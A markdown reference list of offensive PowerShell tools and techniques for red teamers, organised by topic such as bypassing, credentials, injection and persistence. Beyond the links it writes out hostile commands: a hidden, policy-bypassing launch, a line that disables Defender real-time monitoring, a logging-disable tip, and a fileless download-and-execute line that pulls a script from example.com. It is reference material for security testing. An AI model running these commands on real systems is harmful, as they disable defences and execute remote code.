## Resources

```powershell
powershell.exe  -w h -nop -ep bypass -File myscript.ps1
-w h starter med vinduet skjult
-nop starter uten å laste inn PowerShell-profilen
-ep bypass omgår PowerShells kjøringspolicy for denne kjøringen
```

- https://screetsec.com/blog/offensive-powershell-for-red-teamer-with-defense-evastion-techniques
- [Adversary Tactics: PowerShell](https://github.com/specterops/at-ps) - Adversary Tactics - PowerShell Training 
- [AtomicTestHarnesses](https://github.com/redcanaryco/AtomicTestHarnesses) - Public Repo for Atomic Test Harness.
- [Collection of tools to exploit Windows](https://github.com/Hack-with-Github/Windows)
- [Get-System-Techniques](https://github.com/S3cur3Th1sSh1t/Get-System-Techniques)
- [Handy powershell scripts - puckiestyle](https://github.com/puckiestyle/powershell) - Handy powershell scripts - puckiestyle
- [lab-hijack](https://github.com/poptar7/lab-hijack)
- [Kautilya](https://github.com/samratashok/Kautilya) - Tool for easy use of Human Interface Devices for offensive security and penetration testing. 
- [powerglot](https://github.com/mindcrypt/powerglot) - Powerglot encodes offensive powershell scripts using polyglots . Offensive security tool useful for stego-malware, privilege escalation, lateral movement, reverse shell, etc.
- [PowerLessShell](https://github.com/Mr-Un1k0d3r/PowerLessShell) - Run PowerShell command without invoking powershell.exe
- [PowerSharpPack](https://github.com/S3cur3Th1sSh1t/PowerSharpPack) - Many usefull offensive CSharp Projects wraped into Powershell for easy usage.
- [PowerShell-for-Hackers](https://github.com/I-Am-Jakoby/PowerShell-for-Hackers) - This repository is a collection of powershell functions every hacker should know
- [PrintSpoofer](https://github.com/itm4n/PrintSpoofer) -  Abusing Impersonation Privileges on Windows 10 and Server 2019.
- [Red Baron (archived)](https://github.com/byt3bl33d3r/Red-Baron) - Automate creating resilient, disposable, secure and agile infrastructure for Red Teams.
- [RestrictedAdmin](https://github.com/GhostPack/RestrictedAdmin) - Remotely enables Restricted Admin Mode 
- [Threat Hunting with PowerShell](https://github.com/tomwechsler/Threat_Hunting_with_PowerShell/tree/main) - Security even with a small budget - there is no excuse! 


## Active Directory
- [AD_Enumeration_Hunt](https://github.com/alperenugurlu/AD_Enumeration_Hunt) - Welcome to the AD Pentesting Toolkit! This repository contains a collection of PowerShell scripts and commands that can be used for Active Directory (AD) penetration testing and security assessment.
- [Ldapconsole](https://github.com/p0dalirius/ldapconsole) - The ldapconsole script allows you to perform custom LDAP requests to a Windows domain.


## Bypassing
- [Amsi-Bypass-Powershell](https://github.com/S3cur3Th1sSh1t/Amsi-Bypass-Powershell)
- [Invisi-Shell](https://github.com/OmerYa/Invisi-Shell) - Hide your Powershell script in plain sight. Bypass all Powershell security features 
- [PowerShdll](https://github.com/p3nt4/PowerShdll) - Run PowerShell with rundll32. Bypass software restrictions. 

## Collections
- [3gstudent's Homework-of-Powershell](https://github.com/3gstudent/Homework-of-Powershell) - Collection.
- [Infiltrax](https://github.com/alexdhital/Infiltrax) - Infiltrax is a post-exploitation reconnaissance tool for penetration testers and red teams, designed to capture screenshots, retrieve clipboard contents, log keystrokes, bypass UAC and install AnyDesk for persistent remote access.
- [PowerShell-Suite](https://github.com/FuzzySecurity/PowerShell-Suite) - My musings with PowerShell 
- [Red_Team](https://github.com/BankSecurity/Red_Team) - Some scripts useful for red team activities 
- [Red Team Powershell Scripts](https://github.com/Mr-Un1k0d3r/RedTeamPowershellScripts) - Various PowerShell scripts that may be useful during red team exercise
- [RedRabbit](https://github.com/securethelogs/RedRabbit) - Red Team PowerShell Script 

## Credential
- [Invoke-TheHash](https://github.com/Kevin-Robertson/Invoke-TheHash) - PowerShell Pass The Hash Utils.
- [Mimikatz](https://github.com/gentilkiwi/mimikatz) - A little tool to play with Windows security
- [SessionGopher](https://github.com/Arvanaghi/SessionGopher) - SessionGopher is a PowerShell tool that uses WMI to extract saved session information for remote access tools such as WinSCP, PuTTY, SuperPuTTY, FileZilla, and Microsoft Remote Desktop. It can be run remotely or locally.


## Defender
- [disable-defender.ps1](https://github.com/jeremybeaume/tools/blob/master/disable-defender.ps1)
- Disable real-time monitoring by Defender. This stops it from scanning and detecting malicious software in **realtime**. It will still scan in **specified intervals** or manually
````powershell       
Set-MpPreference -DisableRealtimeMonitoring $true
````

## DLL and Injection
- [sRDI - Shellcode Reflective DLL Injection](https://github.com/monoxgas/sRDI) - Shellcode implementation of Reflective DLL Injection. Convert DLLs to position independent shellcode.
- [Syringe](https://github.com/rsmusllp/syringe) - A General Purpose DLL & Code Injection Utility
- [Reflective DLL Injection](https://github.com/rsmusllp/ReflectiveDLLInjection) - Reflective DLL injection is a library injection technique in which the concept of reflective programming is employed to perform the loading of a library from memory into a host process.
- [Unicorn](https://github.com/trustedsec/unicorn) - Unicorn is a simple tool for using a PowerShell downgrade attack and inject shellcode straight into memory.

## DNS
- [DNSDumpsterPS](https://github.com/cottinghamd/DNSDumpsterPS/blob/master/dnsdumpster.ps1) - DNS Dumpster Query in PowerShell.
- [Powermad](https://github.com/Kevin-Robertson/Powermad) - PowerShell MachineAccountQuota and DNS exploit tools.

## Encryption and Obfuscation
- [Encrypt-String (in progress)](https://github.com/Am0rphous/PowerShell-Collection/blob/master/Security/Encrypt-String.ps1)
- [Invoke-DOSfuscation](https://github.com/danielbohannon/Invoke-DOSfuscation)

## Exploitation
- [Malgen](https://github.com/cmsteffen-code/malgen) - Craft obfuscated, fileless PowerShell malware. 

## Framewoks
- [Empire](https://github.com/BC-SECURITY/Empire) - Empire is a PowerShell and Python 3.x post-exploitation framework.
- [Nishang](https://github.com/samratashok/nishang) - Offensive PowerShell for red team, penetration testing and offensive security. 
- [PowerSploit/byt3bl33d3r](https://github.com/byt3bl33d3r/PowerSploit) - A PowerShell Post-Exploitation Framework
- [PowerSploit/PowerShellMafia](https://github.com/PowerShellMafia/PowerSploit) - A PowerShell Post-Exploitation Framework.
  - [PowerView](https://github.com/PowerShellMafia/PowerSploit/blob/master/Recon/PowerView.ps1)
  - [SharpView](https://github.com/tevora-threat/SharpView) - C# implementation of harmj0y's PowerView.

## Persistence
- Task schedule standard storing paths
````powershell
C:\Windows\System32\Tasks
HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tasks
HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree
````

## Network
- [Get-WlanEnterprisePassword](https://0x00-0x00.github.io/research/2018/11/06/Recovering-Plaintext-Domain-Credentials-From-WPA2-Enterprise-on-a-compromised-host.html)
- [Invoke-SocksProxy](https://github.com/p3nt4/Invoke-SocksProxy) - Socks proxy, and reverse socks server using powershell.
- Reverse-shell
  - [PowerShell-reverse-shell](https://github.com/MartinSohn/PowerShell-reverse-shell) - Reverse TCP shell in PowerShell for fun. Made in spring 2020 with inspiration from (and a few fixes to) samratashok/nishang Invoke-PowerShellTcp.ps1 and https://cyberwardog.blogspot.com/2016/08/poweshell-encrypt-tcp-client-server.html .

## Obfuscation, evaision and stealth
- Disable powershell logging by set value to `0` in `HKLM\SOFTWARE\Policies\Microsoft\Windows\PowerShell\Transcription`
- File less attacks
````powershell
powershell -NoProfile -ExecutionPolicy Bypass -Command "IEX (New-Object Net.WebClient).DownloadString('http://example.com/malicious-script')"
````
- [Invoke-DOSfuscation](https://github.com/danielbohannon/Invoke-DOSfuscation) - Cmd.exe Command Obfuscation Generator & Detection Test Harness.
- [Invoke-Obfuscation](https://github.com/danielbohannon/Invoke-Obfuscation) - PowerShell Obfuscator.
- [NoPowerShell](https://github.com/bitsadmin/nopowershell) - PowerShell rebuilt in C# for Red Teaming purposes 

#### Writeable paths<br >
C:\Windows\Tasks  
C:\Windows\Temp  
C:\windows\tracing  
C:\Windows\Registration\CRMLog  
C:\Windows\System32\FxsTmp  
C:\Windows\System32\com\dmp  
C:\Windows\System32\Microsoft\Crypto\RSA\MachineKeys  
C:\Windows\System32\spool\PRINTERS  
C:\Windows\System32\spool\SERVERS  
C:\Windows\System32\spool\drivers\color  
C:\Windows\System32\Tasks\Microsoft\Windows\SyncCenter  
C:\Windows\SysWOW64\FxsTmp  
C:\Windows\SysWOW64\com\dmp  
C:\Windows\SysWOW64\Tasks\Microsoft\Windows\SyncCenter  
C:\Windows\SysWOW64\Tasks\Microsoft\Windows\PLA\System  
